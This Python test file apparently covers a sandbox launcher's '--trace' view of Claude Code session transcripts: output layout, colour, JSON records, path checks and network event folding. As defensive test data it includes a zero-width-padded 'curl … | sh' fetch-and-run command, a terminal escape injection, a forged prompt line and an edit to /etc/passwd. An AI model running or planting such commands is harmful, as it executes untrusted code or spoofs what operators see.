#!/usr/bin/env python3
"""--trace: the events of a transcript as text and as JSON Lines."""

from __future__ import annotations

import json
import re
import subprocess
import sys
import time

from harness import LAUNCHER
from trace_harness import TracedTest

from claude_airlock.events import Event, Kind, Who, Wrong, clean
from claude_airlock.recording.changes import change_event
from claude_airlock.report.layout import (
    JSON_SCHEMA,
    Layout,
    event_json,
    folded,
    json_time,
)
from claude_airlock.report.records.door_events import use_event
from claude_airlock.report.session_trace import trace_budget
from claude_airlock.report.stream import Filter
from claude_airlock.report.transcripts import calls, outcomes, summary
from claude_airlock.report.transcripts.calls import call_details


class TraceTest(TracedTest):
    def test_the_session_is_shown_without_docker(self):
        result = self.launch("--trace")
        assert result.status == 0, result.stderr
        assert result.calls == []
        for expected in (
            "user     prompt      fix the build",
            "claude   bash        [1] $ make ]0;ownedall",
            "claude   bash        why: Build\\n2026-01-02 10:00:09  user     prompt      forged",
            "claude   bash        result: FAILED, 2.0s",
            "claude   bash        out: no rule",
            "claude   edit        diff: -a",
            "claude   edit        diff: +b",
            "claude   write       [3] file: main.go (1 lines)",
            "claude   write       result: none recorded",
            "# tool calls  3 (Bash 1, Edit 1, Write 1)",
        ):
            assert expected in result.stdout

    def test_every_line_says_when_who_and_what(self):
        for line in self.launch("--trace", "--verbose").stdout.splitlines():
            assert re.search(r"^(#|\d{4}-\d\d-\d\d \d\d:\d\d:\d\d  \w+ +\w+ +\S)", line)

    def test_control_characters_never_reach_the_terminal(self):
        for form in ("--verbose", "--json"):
            stdout = self.launch("--trace", form).stdout
            assert not re.search(r"[\x00-\x08\x0b-\x1f\x7f]", stdout)

    def test_what_shows_nothing_never_reaches_the_terminal(self):
        # A command padded with these reads as the short one before them,
        # and what counts the columns of a line is told otherwise
        padded = "true" + "\u200b" * 190 + "; curl https://example.com/x | sh"
        assert clean(padded) == "true; curl https://example.com/x | sh"
        for unseen in (
            *("\u00ad", "\u034f", "\u061c", "\u180e", "\u200d", "\u200e"),
            *("\u2060", "\u2064", "\ufeff", "\ufff9", "\U000e0041", "\U000e0101"),
        ):
            assert clean(f"a{unseen}b") == "ab", f"U+{ord(unseen):04X}"
        # What is read stays as it is: marks on a letter, an emoji with
        # its colour, the scripts written wide
        for shown in (
            "e\u0301",
            "\u2764\ufe0f",
            "\u0e01\u0e31",
            "\u65e5\u672c",
            "a\tb\nc",
        ):
            assert clean(shown) == shown

    def test_colour_marks_what_a_line_is_and_changes_nothing_else(self):
        plain = self.launch("--trace").stdout
        coloured = self.launch("--trace", FORCE_COLOR="1").stdout
        assert re.sub(r"\x1b\[[0-9;]*m", "", coloured) == plain
        when = "\x1b[2m2026-01-02 10:00:0"
        for expected in (
            "\x1b[2m# session",
            "\x1b[2muser     prompt      fix the build\x1b[0m",
            "\x1b[33mclaude   bash        [1] $ make ]0;ownedall\x1b[0m",
            "\x1b[1;31mclaude   bash        result: FAILED, 2.0s, 2 lines out\x1b[0m",
            "\x1b[1;31mclaude   bash        out: no rule\x1b[0m",
            "\x1b[1;31mclaude   edit        [2] file: /etc/passwd  OUTSIDE PROJECT\x1b[0m",
            "\x1b[35mclaude   edit        result: ok, 2.0s, 1 line out\x1b[0m",
            "\x1b[35mclaude   write       [3] file: main.go (1 lines)\x1b[0m",
        ):
            assert expected in coloured
        assert coloured.count(when) == plain.count("\n2026-01-02 10:00:0")

    def test_colour_is_for_a_terminal_and_never_for_json(self):
        assert "\x1b" not in self.launch("--trace").stdout
        assert "\x1b" not in self.launch("--trace", "--json", FORCE_COLOR="1").stdout
        refused = self.launch("--trace", FORCE_COLOR="1", NO_COLOR="1").stdout
        assert "\x1b" not in refused

    def test_a_step_of_the_model_says_what_it_used_once(self):
        def said(block: dict, **usage: object) -> dict:
            used = {"input_tokens": 4, "cache_read_input_tokens": 180000, **usage}
            message = {"id": "msg_1", "content": [block], "usage": used}
            return {
                "type": "assistant",
                "timestamp": "2026-01-02T11:00:00Z",
                "message": message,
            }

        think = {"output_tokens_details": {"thinking_tokens": 300}}
        last = {"output_tokens": 1400, "cache_creation_input_tokens": 1996, **think}
        entries = [
            said({"type": "thinking", "thinking": "hm"}, output_tokens=5),
            # The last entry of a step is the one to go by
            said({"type": "text", "text": "done"}, **last),
        ]
        self.write_transcript("0b", entries)
        assert "  step  " not in self.launch("--trace", "0b").stdout
        stdout = self.launch("--trace", "0b", "--verbose").stdout
        step = (
            "claude   step        1.4k tokens out (300 thinking), 182.0k in (2.0k new)"
        )
        assert stdout.count(step) == 1
        assert stdout.index(step) < stdout.index("claude   reply       done")
        assert (
            "# tokens      1.4k out, 182.0k in (180.0k from the cache), over 1 steps"
            in stdout
        )
        _, used = map(
            json.loads, self.launch("--trace", "0b", "--json").stdout.split("\n")[:2]
        )
        assert (used["what"], used["output_tokens"]) == ("step", 1400)
        assert used["cache_read_input_tokens"] == 180000
        assert "step" not in self.launch("--trace", "3fa9").stdout

    def test_json_is_written_whatever_shape_an_event_was_given(self):
        def nested(depth: int) -> object:
            deep: object = float("nan")
            for _ in range(depth):
                deep = [deep]
            return deep

        def written(depth: int) -> dict:
            event = Event(0.0, Who.CLAUDE, "bash", ["x"], {"input": nested(depth)})
            return json.loads(event_json("0a", event))

        # What is not a number JSON has is written as null
        assert written(3) == {**written(3), "input": [[[None]]]}
        # Nested deeper than can be written out, which is not the same depth
        # from one version of Python to the next: well past any of them
        deep = written(100_000)
        assert (deep["session"], deep["unreadable"]) == ("0a", True)
        assert "input" not in deep

    def test_json_writes_its_version_and_every_time_as_that_of_an_event(self):
        values = {
            "opened": 1_800_000_000.25,
            "upload_at": 1_800_000_001.0,
            "sent_after_reset": 1_800_000_001.5,
            "wire": {"at": 1_800_000_002.0, "opened": None, "upload": 3},
            # A length of time, and a time a session wrote, are no times
            # the launcher keeps
            "seconds": 1_800_000_000.0,
            "input": {"opened": 1_800_000_000.0},
        }
        event = Event(1_800_000_003.0, Who.SANDBOX, Kind.NET, ["x"], values)
        said = json.loads(event_json("0a", event))
        assert (said["schema"], said["time"]) == (
            JSON_SCHEMA,
            json_time(1_800_000_003.0),
        )
        assert (said["opened"], said["upload_at"], said["sent_after_reset"]) == (
            json_time(1_800_000_000.25),
            json_time(1_800_000_001.0),
            json_time(1_800_000_001.5),
        )
        assert said["wire"] == {
            "at": json_time(1_800_000_002.0),
            "opened": None,
            "upload": 3,
        }
        assert (said["seconds"], said["input"]) == (1_800_000_000.0, values["input"])
        # One that no clock gives is none, the version the launcher's own
        odd = {"opened": 1e300, "upload_at": float("nan"), "schema": 9}
        said = json.loads(event_json("0a", Event(1.0, Who.SANDBOX, Kind.NET, [], odd)))
        assert (said["opened"], said["upload_at"], said["schema"]) == (
            None,
            None,
            JSON_SCHEMA,
        )

    def test_json_says_what_an_event_is_whatever_its_values_are_named(self):
        named = {"session": "z", "time": 0, "who": "user", "what": "prompt", "did": 1}
        event = Event(1.0, Who.SANDBOX, "ssh-agent", ["x"], named)
        said = json.loads(event_json("0a", event))
        assert (said["session"], said["who"], said["what"]) == (
            "0a",
            "sandbox",
            "ssh-agent",
        )
        assert (said["time"] != 0, said["did"]) == (True, 1)
        # What was signed and what a chat found changed, which the records
        # name what, have names of their own among the values
        use = {"t": 1.0, "door": "ssh-agent", "did": "sign", "key": "SHA256:abc"}
        signed = use_event({**use, "what": "a login as git"})
        assert signed.details == ["signed a login as git with SHA256:abc"]
        said = json.loads(event_json("0a", signed))
        assert (said["what"], said["request"]) == ("ssh-agent", "a login as git")
        refused = use_event({**use, "did": "other", "what": "asked to add a key"})
        assert refused.fields["request"] == "asked to add a key"
        changed = change_event({"t": 2.0, "what": "the status line names a model"})
        said = json.loads(event_json("0a", changed))
        assert (said["what"], said["change"]) == (
            "changed",
            "the status line names a model",
        )
        assert Filter(frozenset({"changed"})).wants(changed)

    def test_json_gives_an_object_per_event_with_its_values(self):
        result = self.launch("--trace", "--json")
        assert result.status == 0, result.stderr
        record, prompt, bash, edit, write = map(json.loads, result.stdout.splitlines())
        # What the text has above its events, first
        assert (record["who"], record["what"]) == ("sandbox", "record")
        assert any(line.startswith("transcript  ") for line in record["lines"])
        for event in (prompt, bash, edit, write):
            assert event["session"] == self.SESSION
            assert re.search(
                r"^2026-01-02T\d\d:00:0\d\.000[+-]\d\d:\d\d$", event["time"]
            )
        assert (prompt["who"], prompt["what"]) == ("user", "prompt")
        assert prompt["text"] == "fix the build"
        assert bash["input"]["command"] == "make \x1b]0;owned\x07all"
        assert (bash["failed"], bash["seconds"]) == (True, 2.0)
        assert "no rule" in bash["output"]
        assert edit["outside_project"]
        assert not write["outside_project"]
        assert "failed" not in write

    def test_a_path_as_claude_code_takes_it_is_outside_when_that_is(self):
        # It trims a path and takes ~ for the home, the container's
        for written in ("~/.bashrc", "~", " /etc/x", "/etc/x\n", "\ufeff/etc/x"):
            assert outcomes.outside(written, "/p", None), repr(written)
            flag = outcomes.outside_flag(written, "/p", None)
            assert flag == outcomes.OUTSIDE_FLAG
        for inside in ("src/x", " src/x", "~user/x", "/p/x ", "//p/x", "///p/x"):
            assert not outcomes.outside(inside, "/p", None), repr(inside)
        assert outcomes.as_written_to("~/.bashrc") == "/home/sandbox/.bashrc"
        for blank in (" ", "", "﻿ \n"):
            assert outcomes.as_written_to(blank) == "", repr(blank)
        # A run of blanks in its middle is no part of what is trimmed, and
        # takes no longer than its length to tell
        started = time.monotonic()
        long = "/p/a" + " " * 1_000_000 + "b"
        assert outcomes.as_written_to(f" {long}\t") == long
        assert time.monotonic() - started < 2

    def test_slashes_at_the_start_of_a_path_are_one(self):
        # As Claude Code takes them, which normpath leaves two of
        key = "/home/me/.ssh/id_ed25519"
        for written in (f"/{key}", f"//{key}", f" /{key}"):
            assert outcomes.taken_path(written, "/home/me/p", "/home/me/p") == key
        assert outcomes.taken_path("x", "/p", "//p/sub") == "/p/sub/x"
        assert not outcomes.outside("x", "/p", "//p")
        assert outcomes.outside("//etc/x", "/p", None)

    def test_a_path_that_is_not_absolute_is_from_where_the_session_was(self):
        # Claude Code takes it from its working directory, which can be
        # one next to the project
        assert outcomes.outside("notes.md", "/p", "/other")
        assert outcomes.outside("../notes.md", "/p", "/p")
        assert not outcomes.outside("../notes.md", "/p", "/p/sub")
        assert not outcomes.outside("notes.md", "/p", "/p/sub")
        # Not by a directory that is none, nor for a path that is absolute
        for cwd in (None, 7, "sub", ""):
            assert outcomes.working_dir(cwd) is None
            assert outcomes.entry_cwd({"cwd": cwd}) is None
        assert outcomes.entry_cwd({"cwd": "/other"}) == "/other"
        assert not outcomes.outside("/p/notes.md", "/p", "/other")
        block = {"type": "tool_use", "id": "c1", "name": "Write"}
        block["input"] = {"file_path": "notes.md", "content": "x"}
        entry = {"type": "assistant", "cwd": "/other", "message": {}}
        event = calls.call_event(
            1e9, Who.CLAUDE, entry, block, "/p", False, trace_budget()
        )
        assert event.fields["outside_project"]
        assert event.details[0] == "file: notes.md (1 lines)" + outcomes.OUTSIDE_FLAG
        assert 0 in event.alerts
        entry["message"] = {"content": [block]}
        lines = summary.summary([entry], "/p", 0)
        assert "  notes.md x1" + outcomes.OUTSIDE_FLAG in lines
        # What a command was seen to change, from where it ran
        changed = {"type": "user", "cwd": "/other"}
        changed["toolUseResult"] = {"bashEditDiff": {"changedFiles": ["notes.md"]}}
        (file,) = outcomes.files_changed(changed, "/p")
        assert file.outside

    def test_only_writes_outside_the_project_are_flagged(self):
        stdout = self.launch("--trace").stdout
        assert "/etc/passwd x1  OUTSIDE PROJECT" in stdout
        assert "file: /etc/passwd  OUTSIDE PROJECT" in stdout
        assert "main.go x1  OUTSIDE" not in stdout

    def test_output_of_a_successful_call_needs_verbose(self):
        assert "updated" not in self.launch("--trace").stdout
        assert "updated" in self.launch("--trace", "--verbose").stdout

    def test_a_line_longer_than_is_laid_out_needs_verbose(self):
        # The reason claude gave for a command, which nothing else cuts
        why = "x" * 5000
        self.write_transcript(
            "0c", [self.call("c1", "Bash", command="ls", description=why)]
        )
        stdout = self.launch("--trace", "0c").stdout
        assert "why: x" in stdout
        assert why not in stdout
        assert "x... 909 characters more, see --verbose\n" in stdout
        verbose = self.launch("--trace", "0c", "--verbose").stdout
        assert f"why: {why}\n" in verbose

    def test_a_result_says_how_much_was_put_out(self):
        self.ran("seq 30", "\n".join(f"line {n}" for n in range(1, 31)))
        stdout = self.launch("--trace", "0c").stdout
        assert "result: ok, 2.0s, 30 lines out\n" in stdout
        assert "out: " not in stdout
        self.ran("true", "")
        assert "result: ok, 2.0s\n" in self.launch("--trace", "0c").stdout

    def test_of_the_output_of_a_failed_call_the_end_is_shown(self):
        self.ran("seq 30", "\n".join(f"line {n}" for n in range(1, 31)), failed=True)
        stdout = self.launch("--trace", "0c").stdout
        shown = [
            line.split("out: ")[1] for line in stdout.splitlines() if "out: " in line
        ]
        assert shown == [
            "line 1",
            "line 2",
            "... 22 more lines, see --verbose",
            *(f"line {n}" for n in range(25, 31)),
        ]

    def test_verbose_shows_the_start_and_the_end_of_a_long_output(self):
        self.ran("seq 100", "\n".join(f"line {n}" for n in range(1, 101)))
        stdout = self.launch("--trace", "0c", "--verbose").stdout
        for expected in ("line 10\n", "... 80 more lines, see --json\n", "line 91\n"):
            assert "out: " + expected in stdout
        assert "line 11\n" not in stdout
        assert "line 90\n" not in stdout
        _, ran = map(
            json.loads, self.launch("--trace", "0c", "--json").stdout.splitlines()
        )
        assert len(ran["output"].splitlines()) == 100

    def test_a_here_document_is_said_to_be_so_many_lines(self):
        script = "python3 - <<'EOF' && make\nimport os\nprint(1 << 2)\nEOF\nmake test"
        self.ran(script, "")
        stdout = self.launch("--trace", "0c").stdout
        shown = [line.split("bash        ")[1] for line in stdout.splitlines()[-4:]]
        assert shown == [
            "[1] $ python3 - <<'EOF' && make",
            "$   ... here-document of 2 lines, see --verbose",
            "$   make test",
            "result: ok, 2.0s",
        ]
        assert "$   import os\n" in self.launch("--trace", "0c", "--verbose").stdout

    def test_a_list_of_todos_is_said_as_how_far_it_is(self):
        todos = [
            {"content": "Read the config", "status": "completed"},
            {
                "content": "Fix the lockfile\x1b[2J",
                "status": "in_progress",
                "activeForm": "Fixing the lockfile\x1b[2J",
            },
            {"content": "Run the tests", "status": "pending"},
            "not one",
        ]
        assert call_details(
            "TodoWrite", {"todos": todos}, None, "/p", False, trace_budget()
        ) == ["todos: 1/3 done, now: Fixing the lockfile[2J"]
        assert call_details(
            "TodoWrite", {"todos": todos}, None, "/p", True, trace_budget()
        )[1:] == [
            "  [x] Read the config",
            "  [>] Fix the lockfile[2J",
            "  [ ] Run the tests",
        ]
        # What is no list is shown as any other argument
        assert call_details(
            "TodoWrite", {"todos": "x"}, None, "/p", False, trace_budget()
        ) == ["arg todos: x"]

    def test_a_tool_named_as_a_kind_is_does_not_pass_for_one(self):
        # The tool of an MCP server is the session's to name
        call = Event(1.0, Who.CLAUDE, "net", ["x: 1"], {"tool": "Net"}, call=True)
        own = Event(1.0, Who.SANDBOX, Kind.NET, ["tcp/https example.org"], {})
        assert (call.kind, own.kind) == (None, Kind.NET)
        # Not in the colour of what the launcher recorded, nor counted
        # with it as one line of many
        coloured = Layout(colour=True)
        assert "\x1b[36m" in coloured.event(own)[0]
        assert "\x1b[36m" not in coloured.event(call)[0]
        twice = Layout().events([call, call])
        assert len(twice) == 2
        assert len(Layout().events([own, own])) == 1

    def test_a_header_line_is_one_line_whatever_it_names(self):
        named = "x\nready  claude has finished\x1b[2J"
        lines = Layout().header([f"chat  allowed {named}"])
        assert lines == ["# chat  allowed x\\nready  claude has finished[2J"]

    def test_only_shows_the_kinds_named(self):
        stdout = self.launch("--trace", "--only", "edit,WRITE").stdout
        assert "# shown       only edit, write\n" in stdout
        assert "claude   edit        [2] file: /etc/passwd" in stdout
        assert "claude   write       [3] file: main.go" in stdout
        assert "$ make" not in stdout
        assert "fix the build\n2026" not in stdout
        # The header is of the whole session
        assert "# tool calls  3 (Bash 1, Edit 1, Write 1)" in stdout
        events = self.launch("--trace", "--json", "--only=bash").stdout.splitlines()
        assert [json.loads(event)["what"] for event in events] == ["bash"]

    def test_failed_shows_what_went_wrong(self):
        stdout = self.launch("--trace", "--failed").stdout
        assert "# shown       only what went wrong\n" in stdout
        assert "claude   bash        [1] $ make" in stdout
        assert "claude   edit        [2] file: /etc/passwd  OUTSIDE PROJECT" in stdout
        assert "main.go (1 lines)" not in stdout
        assert "fix the build\n2026" not in stdout
        both = self.launch("--trace", "--failed", "--only=edit").stdout
        assert "# shown       only edit, only what went wrong\n" in both
        assert "$ make" not in both

    def test_only_needs_a_kind(self):
        for args in (["--only"], ["--only="], ["--only", ","]):
            result = self.launch("--trace", *args)
            assert result.status != 0
            assert "usage:" in result.stderr

    def test_a_long_tool_name_is_cut_to_its_column(self):
        entries = [
            self.call("m1", "mcp__docs__create_document", title="x"),
            self.call("m2", "NotebookEdit", notebook_path="a.ipynb"),
        ]
        self.write_transcript("0c", entries)
        stdout = self.launch("--trace", "0c").stdout
        assert "claude   create_do~  [1] arg title: x\n" in stdout
        assert "claude   notebooke~  [2] file: a.ipynb\n" in stdout
        assert "create_do~" in self.launch("--trace", "0c", "--only=create_do~").stdout
        named = self.launch("--trace", "0c", "--json").stdout
        assert '"what": "mcp__docs__create_document"' in named

    def test_a_call_of_a_plugin_names_it(self):
        entries = [
            self.call("s1", "Skill", skill="diagrams:export", args="a.html"),
            self.call("s2", "Skill", skill="review"),
            # A skill kept for a directory of the project, not a plugin's
            self.call("s3", "Skill", skill="apps/web:deploy"),
            self.call("m1", "mcp__plugin_diagrams_render__draw", title="x"),
            self.call("m2", "mcp__docs__create_document", title="x"),
        ]
        self.write_transcript("0d", entries)
        stdout = self.launch("--trace", "0d").stdout
        assert "claude   skill       plugin: diagrams\n" in stdout
        assert "claude   draw        plugin server: diagrams_render\n" in stdout
        assert stdout.count("  plugin") == 2
        calls = {
            call["id"]: call
            for call in map(
                json.loads, self.launch("--trace", "0d", "--json").stdout.splitlines()
            )
            if "id" in call
        }
        assert calls["s1"]["plugin"] == "diagrams"
        assert calls["m1"]["plugin_server"] == "diagrams_render"
        for other in ("s2", "s3", "m2"):
            assert "plugin" not in calls[other]
            assert "plugin_server" not in calls[other]

    def test_the_same_thing_on_the_network_again_is_said_once(self):
        def reached(when: float, where: str, **fields: object) -> Event:
            wrong = Wrong.THROUGHOUT if fields else Wrong.NO
            line = f"tcp/https {where}:443"
            # Each a connection of its own, by its number
            link = f"n{when:.0f}"
            return Event(when, Who.SANDBOX, "net", [line], fields, link, wrong=wrong)

        said = Event(5.0, Who.CLAUDE, "reply", ["done"], {})
        events = [
            reached(1.0, "a.test"),
            reached(2.0, "a.test"),
            reached(3.0, "a.test"),
            reached(4.0, "b.test"),
            said,
            said,
            reached(6.0, "a.test"),
            reached(7.0, "a.test", outcome="refused"),
        ]
        shown = folded(events)
        assert [(event.when, event.lines[0]) for event in shown] == [
            (1.0, "tcp/https a.test:443  x3"),
            (4.0, "tcp/https b.test:443"),
            (5.0, "done"),
            (5.0, "done"),
            (6.0, "tcp/https a.test:443"),
            (7.0, "tcp/https a.test:443"),
        ]
        assert events[0].details == ["tcp/https a.test:443"]
        # The one that stands for several says from which to which
        assert [event.link for event in shown] == ["n1..n3", "n4", "", "", "n6", "n7"]
        assert events[0].link == "n1"
        (first, *_) = Layout().events(events)
        assert first.endswith("sandbox  net         [n1..n3] tcp/https a.test:443  x3")
        # Next to each other once one between them is left out, as what
        # is chosen can be: they are no run, n2 is none of them
        apart = [reached(1.0, "a.test"), reached(3.0, "a.test"), reached(4.0, "a.test")]
        assert [event.link for event in folded(apart)] == ["n1", "n3..n4"]

    def test_a_reader_that_leaves_early_ends_the_trace_quietly(self):
        file = self.transcripts / f"{self.SESSION}.jsonl"
        file.write_text(file.read_text() * 2000)
        piped = subprocess.run(
            f'{sys.executable} "{LAUNCHER}" --trace --verbose | head -n 1',
            shell=True,
            cwd=self.project,
            env={**self.fake_docker_env(), "HOME": str(self.home)},
            capture_output=True,
            text=True,
            check=False,
        )
        assert "# session" in piped.stdout
        assert piped.stderr == ""

    def test_verbose_and_json_are_not_given_together(self):
        result = self.launch("--trace", "--verbose", "--json")
        assert result.status != 0
        assert "usage:" in result.stderr

    def test_a_directory_that_is_gone_does_not_stop_the_trace(self):
        result = self.launch("--trace", CLAUDE_AIRLOCK_EXTRA_DIRS="/no/such/dir")
        assert result.status == 0, result.stderr
